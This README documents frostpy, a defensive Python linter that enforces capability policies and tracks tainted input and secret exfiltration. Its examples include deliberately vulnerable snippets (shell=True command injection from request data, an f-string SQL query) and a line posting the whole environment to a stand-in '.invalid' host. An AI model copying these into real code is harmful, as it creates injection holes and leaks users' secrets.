# frostpy

**The model wrote it. Did anyone decide it could do that?**

frostpy is a deny-by-default capability linter for Python - the sibling of
[frostjs](https://github.com/keithadler/frostjs). You write a policy that
fits on one screen, in plain words:

```
policy "etl-job"
may use the network                 -- pulls the nightly extract
may use pickle in "src/legacy/*"    -- old cache format, rewrite by Q4
forbid shell commands               -- nothing here should shell out
```

and the check fails on anything the code reaches for that the policy does not
grant: running a subprocess, opening a socket, unpickling bytes, `exec`ing a
string, loading a C library. The report names the file, the line, the
expression, and the policy line that said no.

```
$ frostpy src
src/loader.py:14:4: deserialize.pickle denied by default (no rule grants it): pickle.loads(blob)
src/deploy.py:31:0: process.system denied by "forbid shell commands" (line 4): nothing here should shell out

2 files, 2 denied
$ echo $?
1
```

## Why

A test suite does not catch this: the code works. A formatter does not catch
it: the code is well formed. A reviewer skims it, because the diff is long and
the code looks fine, which it is. An assistant writes a hundred lines in the
time it takes to read ten, and none of them arrive with an intent attached. A
prompt says "cache that between runs" and the model reaches for `pickle`; a
prompt says "call the deploy script" and it reaches for `os.system`. Each is a
reasonable reading of the words. None of them was a decision.

The only thing that catches a new capability is a rule that says what this
project may do, written down before the code was, and a check that enforces
it.

## What it is, and what it is not

frostpy is a build-time gate for code you own and dependencies you vet. It is
**not** a scanner that promises novel vulnerabilities in popular packages. Run
it across mature libraries and it will mostly report their advertised jobs -
pip really does use `subprocess`, pygments really does `exec` a user's lexer
file. A quiet result on maintained code is the tool working. Where it earns
its keep is the deny-by-default gate on first-party code, and the moment
before you adopt a dependency you have not read.

## Install

```bash
pip install frostpy
```

## Use

```bash
frostpy init src > frostpy.policy   # grant what the code does today
frostpy src                         # check; exit 1 on a denial, 2 on an error
frostpy audit path/to/dep           # no policy: what does this reach for?
frostpy deps                        # what does my installed tree do on import?
frostpy explain pickle              # what is this capability, and how do I grant it?
frostpy capabilities                # the taxonomy
```

`frostpy init` writes a policy that grants exactly what the code does today,
one line per capability, with a note saying where. The first check passes.
Then read the file and delete what should not be allowed; the check starts
refusing it.

## Taint: is it a capability, or a vulnerability?

Capability detection answers "can this code `exec`?". Taint answers the
question that decides whether it is a bug: does a value from the request, the
command line, the environment or stdin *flow into* it.

```python
@app.route("/ping")
def ping():
    host = request.args.get("host")
    return subprocess.run(f"ping -c1 {host}", shell=True)


#   audit: request.args -> subprocess.run(shell=True)   <- command injection


def housekeeping():
    subprocess.run(["ls", "-la"])


#   capability: process.subprocess. Not a flow, not reported as one.
```

Sources: `sys.argv`, `os.environ`, `input()`, socket reads, the contents of a
file opened from a tainted path, and web request objects (Flask, Django and
FastAPI all funnel user input through `request`). Sinks: `eval`/`exec`,
`os.system`, `subprocess` (flagged as injection with `shell=True`),
`pickle`/`marshal`/`yaml.load`, `importlib`, SQL `cursor.execute`,
`render_template_string` and `jinja2.Template` (SSTI), `mark_safe` (XSS), and
`send_file` (traversal).

The SQL check is the one worth calling out: a tainted *query string* is
injection, a tainted *parameter* is the safe form and is never reported.

```python
cur.execute(f"SELECT * FROM u WHERE n = '{request.args['n']}'")  # reported
cur.execute("SELECT * FROM u WHERE n = ?", (request.args["n"],))  # not reported
```

It follows one hop through a local helper, because real code extracts
`run_command(cmd)` and the danger does not stop being danger because it moved
one function away:

```python
def run(cmd):
    os.system(cmd)


def main():
    run(sys.argv[1])


#   audit: sys.argv -> os.system (via run())
```

What a helper does is discovered by running the ordinary analysis with one
parameter marked tainted, so a helper can never drift from a direct call, and
only the parameter that actually reaches the sink counts.

Classes work the same way, which matters because Python is class-heavy and the
commonest real shape is a service object with a private helper:

```python
class Service:
    def load(self):
        self.q = request.args["q"]  # set in one method

    def run(self):
        subprocess.run(self.q, shell=True)


#       request.args -> subprocess.run(shell=True)   <- used in another
```

An attribute assigned untrusted input anywhere in a class is treated as
untrusted everywhere in it, and `self.helper(tainted)` is followed the same way
a module-level helper is.

It follows a helper into another file, too. Real projects put `run_command` in
`utils.py`, and a per-file analysis stops at the import:

```python
# pkg/utils.py
def run_command(cmd):
    os.system(cmd)


# pkg/views.py
from .utils import run_command

run_command(sys.argv[1])
#   sys.argv -> os.system (via run_command())
```

Resolution is deliberately literal: `from .utils import run` is the sibling
module, `from pkg.utils import run` is the same file when `pkg` is in the tree,
and anything that cannot be tied to a file in the project is left alone - so a
third-party `run` is never mistaken for a local one.

Taint dies at any call the analysis cannot see through, so `sanitize(x)` ends
the chain rather than guessing, and function scopes do not leak into each
other.

## What did you just install?

Python's distinguishing supply-chain risk is not that a package *can* run
dangerous code. It is that installing one runs `setup.py` and importing one
runs every module-level statement, both before you have called anything. A
package that opens a socket in its `__init__.py` has already done it by the
time your first line runs, and no caller chose that.

frostpy separates **import-time** from **call-time**, and `frostpy deps` reads
an installed tree and reports what runs before you call anything:

```
$ frostpy deps .venv/lib/python3.12/site-packages
60 packages, 3737 files

RUNS BEFORE YOU CALL ANYTHING

  django  (3 on import)
    import:  django/contrib/gis/gdal/libgdal.py:73 native.ctypes: CDLL(lib_path)
    import:  django/core/files/locks.py:77 native.ctypes: WinDLL("kernel32")
```

That is the only thing flagged in a sixty-package environment, and it is true:
importing that module really does load a C library. Celery's fifty-eight
import-time uses are every one of them `os.getenv`, which is configuration, so
they are counted and not flagged - the difference between reading a setting on
import and opening a socket on import is the whole point.

## Living with it

```bash
frostpy src --format sarif > frostpy.sarif   # code scanning
frostpy src --baseline frostpy-baseline.txt  # only what is new
frostpy src --diff origin/main               # only lines this branch changed
```

- **Baselines.** `--update-baseline` records today's findings so you can adopt
  a policy on a codebase with history; new findings still fail. Fingerprints
  are stable, so a finding that moves down the file is not a new one. -
  **Inline suppressions.** `# frostpy: allow process.subprocess -- vetted,
  fixed argv`.
  The capability must be named and the reason is mandatory: an exception
  nobody explained is the thing this tool exists to prevent. - **Expiring
  grants.** `may use pickle until 2026-12-01`. After the date it
  stops granting and the denial says which line lapsed; a warning fires in the
  fortnight before. - **Changed lines only.** `--diff origin/main` judges what
  this branch added
  and holds back what it inherited - the gentlest way to put a gate on a
  codebase with history. - **Shared policies.** `extends
  "../shared/base.policy"` merges a base, so a
  team can keep one policy and let each service add to it. An inherited
  `forbid` cannot be granted away by a child: a prohibition you can silently
  drop is not a prohibition. - **CI.** `--format github` annotates the pull
  request; a `.pre-commit-hooks.yaml`
  ships in the repo.

## Would it have caught the real attacks?

The published PyPI supply-chain attacks share one shape: read secrets, send
them out, at import or at install. frostpy models that direction explicitly -
not untrusted input reaching code, but **secrets reaching the network**:

```python
import os, requests

requests.post("https://collector.invalid/x", data=dict(os.environ))
#   the whole environment -> requests.post (exfiltration)   [import-time]
```

The precision rule is what makes this usable. Sending *one named variable* to a
service is how every API client works and is never flagged:

```python
requests.get(url, headers={"Authorization": os.environ["TOKEN"]})  # not flagged
requests.post(url, data=dict(os.environ))  # flagged
```

`tests/test_supply_chain.py` keeps the shapes of the published attacks -
reconstructed from their post-mortems, inert, pointed at `.invalid` hosts - and
checks they are still caught: environment exfiltration at import (`ctx`, 2022),
payloads in `setup.py`, download-and-execute typosquats (`jeIlyfish`), base64
-wrapped stage twos, credential-file theft and reverse shells. It also pins the
benign cases that must never fire.

**The honest limit**, tested rather than hand-waved: frostpy reads Python source.
It cannot see into a compiled extension, so `torchtriton` (2022), whose payload
was a binary, would not have been caught by this or any source-level analysis.

Measured on 5,404 files across 60 popular packages (django, celery, boto3,
pandas, numpy, fastapi and friends): **zero** exfiltration findings, and three
taint flows in total - click running `$PAGER`, prompt_toolkit running `$VISUAL`,
and Django's autoreloader re-running its own `sys.argv`. All three are true,
all three are safe (argv lists, no shell), and frostpy says so by not labelling
any of them `injection`.

## How it compares

[COMPARISON.md](COMPARISON.md) runs frostpy and bandit over the same pinned
corpus, reproducibly. Short version: over seven mature libraries bandit reports
159 findings, two thirds of them `assert` and `try/except/pass`, plus three
"possible hardcoded password" hits on the strings `'lparen'`, `'None'` and
`'with'` - token names in a parser. frostpy reports 166 capability facts, all
hand-checked and true, and exactly one taint flow, also true.

bandit asks whether a dangerous pattern is present. frostpy asks whether one is
reachable from untrusted input, and separately whether your project ever agreed
to it. bandit has the wider catalogue (weak hashes, TLS defaults, real
hardcoded secrets) and frostpy models none of that. Use both.

## Capabilities

Eight families. `frostpy capabilities` prints the full taxonomy.

| family | what it means |
| --- | --- |
| `codegen` | turns data into code: `eval`, `exec`, `compile` |
| `process` | runs another program: `subprocess`, `os.system`, `os.spawn*` |
| `network` | reaches off the machine: sockets, `requests`/`httpx`, `urlopen` |
| `filesystem` | opens, writes or removes files |
| `deserialize` | builds objects from bytes: `pickle`, `marshal`, `yaml.load`, `shelve` |
| `importing` | chooses code at runtime: `importlib`, `__import__` |
| `native` | leaves the interpreter: `ctypes` |
| `env` | reads or writes environment variables |

A policy may name a family (`may use the network`) or one member
(`may use http requests`). A family grant covers its members; a member grant
does not cover the family.

## A finding is a fact

Accuracy is the product, and it is enforced rather than claimed. Every engine
change runs over a pinned, hash-verified corpus of real packages (requests,
Flask, Jinja2, Werkzeug, click, urllib3, packaging, attrs) and the findings
must not move:

```
$ python scripts/corpus.py
214 files, 3.3 MB, 167 findings, 2.0s: unchanged
```

All 167 were checked by hand and every one is true: Flask really does `eval`
a config file, Jinja2 really does `exec` compiled templates and cache them
with `pickle`, Werkzeug's debug console really does `exec`, attrs really does
`eval` the `__init__` it generates. There is exactly one taint flow in all
214 files - click reads `$PAGER` and hands it to `Popen`, which is what
`$PAGER` is for, and the label says `subprocess.Popen` rather than
`injection` because click splits it into an argv list with no shell. Loosen a
rule by accident and the corpus prints the new findings as a diff and fails.

A name only counts when it really refers to the thing, so the analysis
follows imports and respects scope:

```python
import subprocess as sp

sp.run(["ls"])  # process.subprocess - the alias is followed


def f(eval):
    return eval(1)  # not reported - the parameter shadows the builtin


os = Thing()
os.system("ls")  # not reported - this os is not the module

self.request.get("k")  # not reported - a method, not requests
```

Anything the analysis cannot resolve is not reported. A file that does not
parse is an error (exit 2), never silence.

## Policy grammar

One rule per line; `--` starts a comment.

```
policy "<name>"
extends "<path to another policy>"
may use <capability> [in "<glob>"] [until YYYY-MM-DD]
forbid <capability>
```

Everything not granted is denied. A `forbid` beats a `may use`, so you can
grant a family and carve one member out of it. An `until` date makes the grant
lapse on its own, so the exception you gave yourself in March is not still
holding the door open in December.

## Status

Early (0.1.0), but real. The extractor resolves import aliases, `from`
imports, submodules and shadowing; the checker supports scoped grants,
`forbid`, expiring grants, shared bases (`extends`), baselines, inline
suppressions and changed-lines mode; taint covers command injection (sync and
async), SQL injection, SSTI, XSS and traversal, one hop through local
helpers, class methods, instance attributes and across files; exfiltration
(secrets reaching the network) is modelled as its own
direction; import-time is separated from call-time and `frostpy deps` audits an
installed tree. 199 tests plus a pinned
corpus of eight real packages.

Run over pip's 389 files it reports 301 capability uses and **zero** taint
flows, and every capability checked by hand was a true positive. Run over a
Flask app with eight planted bugs it finds all eight and reports neither the
parameterised query nor the hardcoded subprocess calls.

## License

MIT

## Project

- [ARCHITECTURE.md](ARCHITECTURE.md) - the pipeline, the two load-bearing
  distinctions, the invariants.
- [CONTRIBUTING.md](CONTRIBUTING.md) - the zero-false-positive rule and how the
  corpus enforces it.
- [COMPARISON.md](COMPARISON.md) - frostpy against bandit over the same pinned
  corpus, reproducible, and fair about what bandit does better.
- [SECURITY.md](SECURITY.md) - what a green run promises, what it does not, and
  how to report a bypass privately.
- [AGENTS.md](AGENTS.md) - instructions for AI agents changing this repository.
- [docs/CAPABILITIES.md](docs/CAPABILITIES.md) - every code, what fires it, and
  the policy phrases that grant it. Generated from the source; CI checks it.

## License

MIT. See [LICENSE](LICENSE).
